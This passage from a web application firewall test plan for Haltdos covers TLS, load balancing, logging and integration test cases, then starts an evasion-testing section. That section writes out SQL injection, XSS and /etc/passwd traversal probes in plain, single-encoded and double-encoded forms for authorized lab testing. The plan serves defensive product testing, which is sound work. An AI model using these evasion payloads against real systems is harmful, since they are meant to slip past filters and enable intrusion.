**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab; SSLKEYLOGFILE and Wireshark.

**Test Procedure:**

1. Send an XSS payload over HTTPS (blocked).
2. Confirm the WAF inspected the encrypted body via Incidents.
3. Following KB 1071, capture and decrypt your own client traffic for analysis.

**Expected Result:**
Encrypted attacks are detected the same as HTTP.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-127: OCSP stapling and session settings

**Test Case ID:** WAF-127

**Feature:** OCSP stapling and session settings

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify SSL Stapling, OCSP verification, Session Caching and Session Timeout.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `openssl s_client -status` and check OCSP response.
2. Resume sessions with `-sess_out/-sess_in` and test timeout.
3. Disable stapling and compare.

**Expected Result:**
Stapled OCSP present when enabled; resumption works within timeout.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-128: HTTP/2

**Test Case ID:** WAF-128

**Feature:** HTTP/2

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify Enable HTTP 2.0 (default Disable) and inspection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `curl --http2 -I https://<WAF>/` before and after enabling.
2. Send SQLi probe over HTTP/2.
3. Check for upstream protocol.

**Expected Result:**
HTTP/2 negotiated only when enabled; attacks still detected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-129: Certificate lifecycle: upload, renew, Let's Encrypt (KB 1028/1075/1076)

**Test Case ID:** WAF-129

**Feature:** Certificate lifecycle: upload, renew, Let's Encrypt (KB 1028/1075/1076)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1028

**Objective:** Verify certificate upload/renew procedures.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Test domain for ACME in lab.

**Test Procedure:**

1. Upload a certificate and key; assign to listener.
2. Renew/replace certificate; confirm no downtime.
3. If Let's Encrypt is used, follow KB 1075/1076 and record issues.

**Expected Result:**
New certificate served; old removed; no service interruption.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.9 Application Security and Advanced Protection (Area I)

Several Area I features are exercised in earlier tests (ML, deception, tamper, defacement, response filtering). The checklist cross-references them.

#### WAF-130: Negative security model: known-bad blocking, unknown allowed

**Test Case ID:** WAF-130

**Feature:** Negative security model: known-bad blocking, unknown allowed

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf

**Objective:** Confirm default behaviour: unlisted unusual-but-legal requests pass while known attack patterns are blocked.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Positive-model rules (Form/Discovery) NOT enabled.

**Test Procedure:**

1. Send 10 unusual-but-legal requests (odd parameters, long text, rare methods allowed by policy).
2. Send 10 known-bad payloads.
3. Tabulate results.

**Expected Result:**
Unusual-but-legal requests pass; known attacks are mitigated. Anything not matched by a signature is allowed (negative model).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-131: Positive security model enforcement (Form Rule + Learning)

**Test Case ID:** WAF-131

**Feature:** Positive security model enforcement (Form Rule + Learning)

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/form_rules

**Objective:** Verify only whitelisted request structure is accepted on a protected URI.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Form Rule on `/profile` for fields `name`, `age`.

**Test Procedure:**

1. Submit expected fields (pass).
2. Add an unexpected field `isAdmin=1`.
3. Omit a required field.
4. Send unexpected method (PUT).

**Expected Result:**
Requests that deviate from the defined structure are mitigated; record whether unexpected fields are blocked (Form rules validate listed fields: unexpected-field handling NOT STATED).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-132: Custom error pages: block page and error page content

**Test Case ID:** WAF-132

**Feature:** Custom error pages: block page and error page content

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/troubleshooting/case-9003

**Objective:** Verify custom HTML pages can replace default error/block responses (Send Custom Response / Error Rules).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Custom pages created.

**Test Procedure:**

1. Configure a Firewall Rule with Send Custom Response; trigger.
2. Configure Error Rule for 404/502.
3. Verify no WAF product/version string and that the incident reference ID is retained/removed as intended.

**Expected Result:**
Branded pages are shown; information disclosure absent.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-133: Security profile management: create, clone, assign, share

**Test Case ID:** WAF-133

**Feature:** Security profile management: create, clone, assign, share

**Edition:** Community 1 profile; Pro 1/FQDN; Ent unlimited

**Documentation Reference:** https://docs.haltdos.com/professional/comparison/

**Objective:** Verify profile lifecycle and edition limits.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two listeners (apps).

**Test Procedure:**

1. Create profile `strict` and `relaxed` (KB 1005 / 1029).
2. Assign strict to listener 1 and relaxed to listener 2.
3. Send the same probe to both; compare.
4. Try to create a second profile on Community/Professional and record the limit message.
5. Change a shared setting and confirm effect on all listeners using the profile.

**Expected Result:**
Each listener enforces its profile; edition limits match the comparison table.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-134: Application-specific policies (Website vs Web Service vs WebSocket)

**Test Case ID:** WAF-134

**Feature:** Application-specific policies (Website vs Web Service vs WebSocket)

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Verify different Application Types change the applicable policies.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. One site, one API, one WS endpoint.

**Test Procedure:**

1. Create profiles with Application Type WEBSITE / WEB SERVICE / WEB SOCKET.
2. Send a JSON POST and an HTML form POST to each.
3. Compare policies applied (JSON/XML vs Web).

**Expected Result:**
Policy set matches the type; differences recorded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-135: Learning and Discovery workflow

**Test Case ID:** WAF-135

**Feature:** Learning and Discovery workflow

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/learning

**Objective:** Verify Learning Mode transitions and Discovery output.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Listener > Learning (v7); KB 1002.

**Test Procedure:**

1. LEARNING ONLY: send varied traffic for 30 min.
2. Check Discovery for URIs, methods, parameters and types.
3. Edit a discovered parameter type; Deploy Learning.
4. Reset Learning (Signatures page) and confirm reset.

**Expected Result:**
Discovery lists learned URIs/params; deployment enforces the profile; reset clears data.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.10 Load Balancing and Availability (Area J) - application delivery, not pure WAF security

These are application delivery capabilities and are assessed separately from security controls. Several monitor/compression/variable pages exist only in v6 documentation: verify the current UI.

#### WAF-136: Health monitors: all types

**Test Case ID:** WAF-136

**Feature:** Health monitors: all types

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/v6/enterprise/waf/listener/monitor/

**Objective:** Verify monitor types (TCP, SSL HELLO, HTTP, HTTPS, DNS, ICMP, SNMP, Custom Script) detect a failing origin (v6 page: confirm in current UI).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin with controllable port/URL.

**Test Procedure:**

1. Create an HTTP monitor: URI `/health`, Match Status 200, Fail 1, Pass 1.
2. Make `/health` return 500; confirm the server is marked DOWN and an incident (HEALTH) appears.
3. Restore; confirm UP.
4. Repeat for TCP and HTTPS; try Custom Script if licensed.

**Expected Result:**
State transitions follow thresholds; HEALTH incidents fire.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-137: Load balancing algorithms

**Test Case ID:** WAF-137

**Feature:** Load balancing algorithms

**Edition:** C+P+E basic; Enterprise advanced

**Documentation Reference:** https://docs.haltdos.com/v6/enterprise/waf/listener/server_groups/loadbalancing/

**Objective:** Verify Round Robin, Least Connections, IP Hash, Persistent Hash, Least Response Time, etc.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. 3 origin servers that identify themselves.

**Test Procedure:**

1. Send 30 requests under Round Robin; count per server.
2. Switch to Least Connections with one slow origin.
3. IP Hash: send from two client IPs.
4. Persistent Hash with a chosen request value.

**Expected Result:**
Distribution matches each algorithm.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-138: Failover and backup servers (KB 1027)

**Test Case ID:** WAF-138

**Feature:** Failover and backup servers (KB 1027)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/servergroup/

**Objective:** Verify traffic fails over to backup servers at the Fail-over Threshold (default 50%).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Group with 2 primary and 1 backup.

**Test Procedure:**

1. Stop one primary; send traffic.
2. Stop both; verify backup serves.
3. Restore primaries; verify return.
4. Measure failover time.

**Expected Result:**
No client-visible errors beyond the detection window; backup used only when needed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-139: Soft down (KB 1026)

**Test Case ID:** WAF-139

**Feature:** Soft down (KB 1026)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1026

**Objective:** Verify draining a server without dropping live sessions.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Start a long download via server A.
2. Set A to soft down.
3. Verify existing session finishes and new ones go elsewhere.

**Expected Result:**
Existing sessions complete; new requests avoid A.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-140: Session persistence

**Test Case ID:** WAF-140

**Feature:** Session persistence

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/v6/enterprise/waf/listener/server_groups/loadbalancing/

**Objective:** Verify Sticky Session Cookie and hash persistence.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Set Sticky Session Cookie name.
2. Send repeated requests with the cookie jar.
3. Remove one server and verify re-pinning.

**Expected Result:**
Same client stays on the same server until it fails.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-141: Caching

**Test Case ID:** WAF-141

**Feature:** Caching

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/loadBalancing/caching/

**Objective:** Verify caching (methods, URI filter, MIME filter, validity, stale use).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Enable Caching; cache `/static` only.

**Test Procedure:**

1. Request `/static/a.css` 5 times (Minimum Use Before Caching default 3).
2. Check origin hit counts.
3. Change origin content and test validity/revalidation.
4. Verify `POST` and `/api` are not cached.

**Expected Result:**
Cached after threshold; origin hits drop; sensitive endpoints not cached.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-142: Compression

**Test Case ID:** WAF-142

**Feature:** Compression

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/v6/enterprise/waf/listener/performance/compression/

**Objective:** Verify compression (levels, minimum length, MIME filters).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Enable Compression (v6 page).

**Test Procedure:**

1. `curl -sI -H "Accept-Encoding: gzip" ...` for text and image responses.
2. Compare sizes; test small bodies (< Min Length).
3. Verify `Vary` header and correct decompression.

**Expected Result:**
Eligible responses are compressed; excluded ones are not.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-143: Upstream connection handling

**Test Case ID:** WAF-143

**Feature:** Upstream connection handling

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify Connection Pool Size, Upstream Keep-Alive, Max Connections, timeouts and retries (server group).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Set low connection/read timeouts; make the origin slow.
2. Verify 504/timeout behaviour and incident.
3. Verify Upstream Retries on a failing server.

**Expected Result:**
Timeouts and retries behave as configured; errors visible in ERROR incidents.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-144: High availability and config sync

**Test Case ID:** WAF-144

**Feature:** High availability and config sync

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/cluster-deployment

**Objective:** Verify Active-Standby (VRRP) / Active-Active failover and Config Sync (KB 3002).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two WAF nodes (lab).

**Test Procedure:**

1. Generate steady traffic; stop the active node.
2. Measure traffic loss and failover time.
3. Change a rule on node A; confirm it syncs to node B.
4. Restore node A.

**Expected Result:**
Failover occurs within the expected window; config consistent. Not applicable on Community/Professional.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.11 Monitoring, Logging and Integration (Area K)

#### WAF-145: Incident record completeness

**Test Case ID:** WAF-145

**Feature:** Incident record completeness

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify DROP and RECORD incidents carry the documented fields.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Generate one DROP and one RECORD event.
2. Open each; check source IP, URL, method, headers, body, triggering rule, reason, timestamp, production and staged rule match info.
3. Filter by date range, resource and category (ALL/DROP/RECORD/ERROR/HEALTH/LOG).

**Expected Result:**
All documented fields are populated; filters work.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-146: Access logging and static extension logging

**Test Case ID:** WAF-146

**Feature:** Access logging and static extension logging

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify Enable Logging (default on), Session Logging, Static Extension Logging, Log Format.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send requests to dynamic and static URLs.
2. Check LOG category (client IP, method, URL, status, bytes, response time, UA).
3. Toggle Static Extension Logging and compare.

**Expected Result:**
Access logs match the traffic; static files logged only when enabled.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-147: Dashboards and reporting

**Test Case ID:** WAF-147

**Feature:** Dashboards and reporting

**Edition:** Basic C/P (1 day); advanced + reports E

**Documentation Reference:** https://docs.haltdos.com/professional/comparison/

**Objective:** Verify dashboards show the generated attack data and scheduled reports run (KB 3005).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Generate attacks of known types and counts.
2. Open dashboards; compare counts with your own tally.
3. Schedule a report (E) and check delivery.
4. Check the 1-day limit on Community/Professional.

**Expected Result:**
Counts reconcile within tolerance; reporting exists only in Enterprise.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-148: Syslog export (KB 1016 / 3010)

**Test Case ID:** WAF-148

**Feature:** Syslog export (KB 1016 / 3010)

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1016

**Objective:** Verify events are sent to a syslog server (UDP 514).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Syslog collector (rsyslog) on the lab network.

**Test Procedure:**

1. Configure Apps > Integration > Syslog.
2. Generate attacks.
3. Verify format, fields and timestamps at the collector.
4. Break the collector and observe WAF behaviour.

**Expected Result:**
Events arrive with source IP, rule and action; WAF is unaffected by collector failure.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-149: SIEM / SOAR / API integration

**Test Case ID:** WAF-149

**Feature:** SIEM / SOAR / API integration

**Edition:** E (comparison table)

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/api-Integration

**Objective:** Verify API token, event retrieval and downstream integration. No SIEM/SOAR configuration page was found in docs: record the method used.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. API token (Integrations > API Tokens).

**Test Procedure:**

1. Create an API token; call the incidents endpoint (see Haltdos API reference).
2. Pull events into a SIEM (via syslog or API) and compare counts.
3. Trigger a SOAR playbook (e.g. block IP via API) if available.
4. Test token revocation.

**Expected Result:**
Events retrievable via API/syslog; token revocation effective.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-150: Threat intelligence source (Platform > Integrations)

**Test Case ID:** WAF-150

**Feature:** Threat intelligence source (Platform > Integrations)

**Edition:** E (custom intel)

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/system/integrations/

**Objective:** Verify custom threat intel ingestion schedule and IP list use.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. HTTP/FTP source serving a list.

**Test Procedure:**

1. Create a source (API, schedule ONCE).
2. Check the sync and listed IPs.
3. Request from a listed IP.

**Expected Result:**
Intel is ingested and enforced; only IPv4/IPv6 addresses/prefixes with poor reputation are supported.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-151: False-positive identification and tuning (Case 9001 / 9007)

**Test Case ID:** WAF-151

**Feature:** False-positive identification and tuning (Case 9001 / 9007)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/troubleshooting/case-9001

**Objective:** Verify the FP workflow: reference ID -> incident -> rule -> whitelist.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. A request that is falsely blocked.

**Test Procedure:**

1. Reproduce the block and capture the reference ID.
2. Find the incident; identify the rule.
3. Use FP Finder / gear icon to tune.
4. Create the whitelist; retest.

**Expected Result:**
Legitimate request passes; attack payload on the same URI is still blocked.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-152: Administrator access control and audit trail

**Test Case ID:** WAF-152

**Feature:** Administrator access control and audit trail

**Edition:** E (RBAC, 2FA, AD/LDAP/RADIUS/TACACS/SAML)

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/

**Objective:** Verify admin accounts, roles, 2FA and audit of config changes.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Platform > System > Management; Security.

**Test Procedure:**

1. Create administrators with different access (KB 3006).
2. Enable 2FA; test login.
3. Apply password policy (KB 1009).
4. Change a rule; locate the audit/event entry (who/when/what).

**Expected Result:**
Least-privilege works; changes are traceable. Dedicated audit-log page NOT FOUND in docs: record where the record appears.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-153: Alarms, e-mail notification and webhooks

**Test Case ID:** WAF-153

**Feature:** Alarms, e-mail notification and webhooks

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/system/integrations/

**Objective:** Verify alerts on malware/attack and webhook delivery (KB 3007).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. SMTP and webhook receiver.

**Test Procedure:**

1. Configure e-mail and a webhook (POST).
2. Trigger an event.
3. Verify delivery and payload fields.

**Expected Result:**
Notifications arrive with the configured payload.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-154: Log retention and forensics

**Test Case ID:** WAF-154

**Feature:** Log retention and forensics

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/platform/

**Objective:** Verify retention settings and forensic data.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Open Settings > Log Retention and Forensics.
2. Confirm retention settings match policy.
3. Generate events and verify they persist after a service restart.

**Expected Result:**
Retention configured; data persists.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

# 10. Advanced Evasion and False-Positive Testing

Evasion tests re-use an attack already blocked in Section 9; a variant that reaches the origin in MITIGATION is a bypass.

## 10.1 Evasion tests

#### WAF-155: Evasion: URL encoding (single)

**Test Case ID:** WAF-155

**Feature:** Evasion: URL encoding (single)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Check that single URL-encoded forms of known payloads are still detected.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. Plain: `?q=' OR '1'='1` (baseline - expect block).
2. Encoded: `?q=%27%20OR%20%271%27%3D%271`.
3. XSS: `?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E`.
4. Traversal: `?file=..%2f..%2fetc%2fpasswd`.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
All encoded variants are mitigated like the plain forms; any variant reaching the origin is a bypass finding.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-156: Evasion: double and triple URL encoding

**Test Case ID:** WAF-156

**Feature:** Evasion: double and triple URL encoding

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Check whether the WAF decodes multiple times.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?q=%2527%2520OR%2520%25271%2527%253D%25271`.
2. `?file=%252e%252e%252fetc%252fpasswd`.
3. Triple encoding of `<script>`.
4. Check whether the origin double-decodes (origin echo shows what it received).

**Expected Result:**
Double-encoded payloads are detected, or at minimum the origin does not decode to an attack. Record the origin's decoding.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-157: Evasion: case variation and keyword splitting

**Test Case ID:** WAF-157

**Feature:** Evasion: case variation and keyword splitting

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify case-insensitive detection and comment-based splitting.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?q=1 UnIoN SeLeCt NULL--`.
